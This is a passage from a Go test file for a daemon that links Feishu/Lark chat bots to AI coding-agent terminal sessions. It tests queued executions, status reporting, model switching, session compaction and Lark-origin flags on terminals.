	if err := host.CompactSession(b, ""); err == nil || !strings.Contains(err.Error(), "No active session") {
		t.Fatalf("CompactSession without worker err = %v", err)
	}

	// 4. 排队队列查看/清空 + StatusExtras + RunningTasksForDiscussion + LatestExecutionForMember
	now := time.Now()
	_, x1, _, err := d.store.PostMessage(store.PostInput{
		Discussion: b.DiscussionKey,
		Body:       "[Feishu chat_id=oc_cmd_ext]\n排查一下音频卡顿",
		Target:     b.MemberID,
		ExecID:     "x_cmd_q1",
		At:         now,
	})
	if err != nil || x1 == nil {
		t.Fatalf("PostMessage queued: %v", err)
	}
	origin := store.TaskOrigin{TaskID: "k_cmd_sub1", DiscussionKey: b.DiscussionKey, MemberID: b.MemberID, CreatedAt: now}
	if err := d.store.AddTaskWithOrigin(store.Task{
		ID: "k_cmd_sub1", Title: "报障 20261224-999", WorkspaceID: w.ID, Agent: "antigravity",
		Status: store.TaskRunning, CreatedAt: now,
	}, &origin); err != nil {
		t.Fatalf("AddTaskWithOrigin: %v", err)
	}
	d.recordExecContextPct(x1.ID, 58)
	d.freezeExecModel(x1.ID, "antigravity", "")

	extras := host.StatusExtras(b)
	if extras.QueuedCount != 1 || extras.RunningTasks != 1 || extras.ContextPct == nil || *extras.ContextPct != 58 {
		t.Fatalf("StatusExtras = %+v, want queued=1 tasks=1 ctx=58", extras)
	}
	tasks := host.RunningTasksForDiscussion(b.DiscussionKey)
	if len(tasks) != 1 || tasks[0].ID != "k_cmd_sub1" {
		t.Fatalf("RunningTasksForDiscussion = %+v", tasks)
	}
	queued := host.QueuedExecutions(b)
	if len(queued) != 1 || queued[0].ID != "x_cmd_q1" || queued[0].Snippet != "排查一下音频卡顿" {
		t.Fatalf("QueuedExecutions = %+v", queued)
	}
	cleared, err := host.ClearQueuedExecutions(b)
	if err != nil || cleared != 1 {
		t.Fatalf("ClearQueuedExecutions = (%d, %v)", cleared, err)
	}
	lastID, lastState, ok := host.LatestExecutionForMember(b.DiscussionKey, b.MemberID)
	if !ok || lastID != "x_cmd_q1" || lastState != store.ExecCancelled {
		t.Fatalf("LatestExecutionForMember = (%q, %q, %v)", lastID, lastState, ok)
	}

	// 5. ListAgentModels 不给无档位模型强填全局档位；SwitchModel 在默认模型下校验非法 effort 与无档位模型
	d.models.mu.Lock()
	if d.models.cache == nil {
		d.models.cache = map[string]cachedModelList{}
	}
	d.models.cache["antigravity"] = cachedModelList{
		list: agent.ModelList{
			Agent:        "antigravity",
			Source:       "cli",
			DefaultModel: "gemini-4-neon",
			Efforts:      []string{"low", "medium", "high"},
			Models: []agent.ModelOption{
				{ID: "gemini-4-neon", Label: "Gemini Neon", Efforts: []string{"low", "medium", "high"}, Default: true},
				{ID: "orchestrator-neon", Label: "Orchestrator (Neon)", Efforts: nil},
			},
		},
		expires: time.Now().Add(time.Minute),
	}
	d.models.mu.Unlock()
	listed := host.ListAgentModels(context.Background(), "antigravity")
	if len(listed) != 2 || len(listed[1].Efforts) != 0 {
		t.Fatalf("ListAgentModels must preserve empty efforts on no-effort model: %+v", listed)
	}
	if _, _, err := host.SwitchModel(b, "", "foobar", false); err == nil {
		t.Fatal("SwitchModel default model with invalid effort must fail")
	}
	if _, _, err := host.SwitchModel(b, "orchestrator-neon", "high", false); err == nil {
		t.Fatal("SwitchModel no-effort model with effort must fail")
	}

	// 6. CompactSession 忙碌态拒绝注入（即便屏幕存在提示符）+ StatusExtras 存活终端压缩后不回退旧冻结百分比
	term := call(t, d.terminalCreate, map[string]any{"workspace": w.ID, "command": []string{"/bin/sh", "-c", "sleep 30"}}).(terminalInfo)
	s := d.liveSession(term.ID)
	sid := "agy_cmd_ext_sid"
	tp := filepath.Join(t.TempDir(), "transcript.jsonl")
	_ = os.WriteFile(tp, []byte(`{"type":"PLANNER_RESPONSE","input_tokens":1000}`+"\n"), 0o600)
	s.mu.Lock()
	s.agent = "antigravity"
	s.mu.Unlock()
	applyAntigravityIdentity(s, sid, "", tp)
	st := s.Agent()
	st.Status = agent.StatusWorking
	s.SetAgent(st)
	// 6. 通过真实 Claim + BindWorker + Finish 绑定存活终端后，验证 CompactSession 忙碌态拒绝注入与压缩后 StatusExtras 不回退
	_, xBind, _, err := d.store.PostMessage(store.PostInput{
		Discussion: b.DiscussionKey,
		Body:       "测试绑定 worker",
		Target:     b.MemberID,
		ExecID:     "x_bind_1",
		At:         now.Add(time.Second),
	})
	if err != nil || xBind == nil {
		t.Fatalf("PostMessage bind: %v", err)
	}
	if _, _, err := d.store.ClaimExecution(store.ClaimInput{
		Exec:   xBind.ID,
		TaskID: "k_bind_compact",
		At:     now.Add(time.Second),
		Render: func(store.ContextSource) (string, []store.ContextEnd) { return "ctx", nil },
	}); err != nil {
		t.Fatalf("ClaimExecution: %v", err)
	}
	if err := d.store.BindWorker(xBind.ID, store.Task{
		ID: "k_bind_compact", WorkspaceID: w.ID, Worker: term.ID, Agent: "antigravity",
		Status: store.TaskRunning, DiscussionID: b.DiscussionKey, CreatedAt: now.Add(time.Second),
	}); err != nil {
		t.Fatalf("BindWorker: %v", err)
	}
	if _, err := d.store.FinishExecution(store.FinishInput{
		RoundCheck: store.RoundCheck{TaskID: "k_bind_compact", Exec: xBind.ID, Worker: term.ID},
		Body:       "done",
		Summary:    "done",
		TaskMsg:    store.Message{ID: "m_bind_done", TaskID: "k_bind_compact", Kind: "done", Body: "done", Outcome: store.TaskDone, CreatedAt: now.Add(2 * time.Second)},
		At:         now.Add(2 * time.Second),
		SkipAck:    true,
	}); err != nil {
		t.Fatalf("FinishExecution: %v", err)
	}
	d.recordExecContextPct(xBind.ID, 77)
	d.freezeExecModel(xBind.ID, "antigravity", "")
	if err := host.CompactSession(b, ""); err == nil || !strings.Contains(err.Error(), "Session is busy") {
		t.Fatalf("CompactSession on working session must fail as busy, got: %v", err)
	}
	// 上报压缩后空上下文：终端存活，StatusExtras 不得回退刚冻结的 77%
	if err := history.ReportAntigravityContext(d.cfg.Home, sid, tp, history.Context{}, time.Now().Add(time.Second)); err != nil {
		t.Fatal(err)
	}
	postCompactExtras := host.StatusExtras(b)
	if postCompactExtras.ContextPct != nil {
		t.Fatalf("StatusExtras after compact on live worker must not fall back to frozen pct, got %d", *postCompactExtras.ContextPct)
	}

	// 7. stripFeishuMetaHeader 剥离多行群上下文块与引用块
	raw := "[Feishu chat_id=oc_1]\n[Auto-triage]\n[Recent group messages (2)]\n张三: 刚才报了个错\n李四: 帮忙看下\n\n真实用户提问内容"
	if got := stripFeishuMetaHeader(raw); got != "真实用户提问内容" {
		t.Fatalf("stripFeishuMetaHeader = %q, want 真实用户提问内容", got)
	}
}

func TestLarkTerminalFlagInLists(t *testing.T) {
	d, w, discNormal := newDiscDaemon(t)
	host := larkHost{d: d}
	b, err := host.EnsureDiscussion(lark.BotConfig{
		ID:             "lbot_flag",
		Name:           "Group Bot",
		WorkspaceID:    w.ID,
		Agent:          "antigravity",
		PermissionMode: lark.PermAsk,
	}, "oc_flag_group", "group", "Dev Group", true)
	if err != nil {
		t.Fatalf("EnsureDiscussion: %v", err)
	}
	larkWorker := call(t, d.terminalCreate, map[string]any{"workspace": w.ID, "command": []string{"/bin/sh", "-c", "sleep 30"}}).(terminalInfo)
	plainTerm := call(t, d.terminalCreate, map[string]any{"workspace": w.ID, "command": []string{"/bin/sh", "-c", "sleep 30"}}).(terminalInfo)
	normalDiscWorker := call(t, d.terminalCreate, map[string]any{"workspace": w.ID, "command": []string{"/bin/sh", "-c", "sleep 30"}}).(terminalInfo)

	// 绑定飞书讨论任务到 larkWorker，绑定普通讨论任务到 normalDiscWorker
	if err := d.store.AddTask(store.Task{
		ID:           "k_lark_flag",
		Title:        "Lark round",
		WorkspaceID:  w.ID,
		Worker:       larkWorker.ID,
		Agent:        "antigravity",
		Status:       store.TaskRunning,
		DiscussionID: b.DiscussionKey,
		CreatedAt:    time.Now(),
	}); err != nil {
		t.Fatalf("AddTask lark: %v", err)
	}
	if err := d.store.AddTask(store.Task{
		ID:           "k_normal_flag",
		Title:        "Normal disc round",
		WorkspaceID:  w.ID,
		Worker:       normalDiscWorker.ID,
		Agent:        "antigravity",
		Status:       store.TaskRunning,
		DiscussionID: discNormal.Key,
		CreatedAt:    time.Now(),
	}); err != nil {
		t.Fatalf("AddTask normal: %v", err)
	}

	// workspaceList 与 terminalList 均准确标出 lark=true
	wsList := call(t, d.workspaceList, map[string]any{}).([]workspaceInfo)
	seen := map[string]bool{}
	for _, wi := range wsList {
		for _, ti := range wi.Terminals {
			seen[ti.ID] = ti.Lark
		}
	}
	if !seen[larkWorker.ID] || seen[plainTerm.ID] || seen[normalDiscWorker.ID] {
		t.Fatalf("workspaceList lark flags mismatch: lark=%v plain=%v normalDisc=%v", seen[larkWorker.ID], seen[plainTerm.ID], seen[normalDiscWorker.ID])
	}

	tList := call(t, d.terminalList, map[string]any{"workspace": w.ID}).([]terminalInfo)
	seen = map[string]bool{}
	for _, ti := range tList {
		seen[ti.ID] = ti.Lark
	}
	if !seen[larkWorker.ID] || seen[plainTerm.ID] || seen[normalDiscWorker.ID] {
		t.Fatalf("terminalList lark flags mismatch: lark=%v plain=%v normalDisc=%v", seen[larkWorker.ID], seen[plainTerm.ID], seen[normalDiscWorker.ID])
	}

	// lost/parked 终端同样能识别飞书来源
	if info := d.lostInfo(store.Terminal{ID: larkWorker.ID, WorkspaceID: w.ID, State: "lost"}); !info.Lark {
		t.Fatalf("lostInfo expected Lark=true for lark worker")
	}
	if info := d.lostInfo(store.Terminal{ID: plainTerm.ID, WorkspaceID: w.ID, State: "lost"}); info.Lark {
		t.Fatalf("lostInfo expected Lark=false for plain terminal")
	}

	// 手机端 State() 同样同步飞书来源标记
	mState := (mobileHost{d: d}).State()
	mSeen := map[string]bool{}
	for _, mw := range mState.Workspaces {
		for _, mt := range mw.Terminals {
			mSeen[mt.ID] = mt.Lark
		}
	}
	if !mSeen[larkWorker.ID] || mSeen[plainTerm.ID] || mSeen[normalDiscWorker.ID] {
		t.Fatalf("mobileHost.State lark flags mismatch: lark=%v plain=%v normalDisc=%v", mSeen[larkWorker.ID], mSeen[plainTerm.ID], mSeen[normalDiscWorker.ID])
	}
}
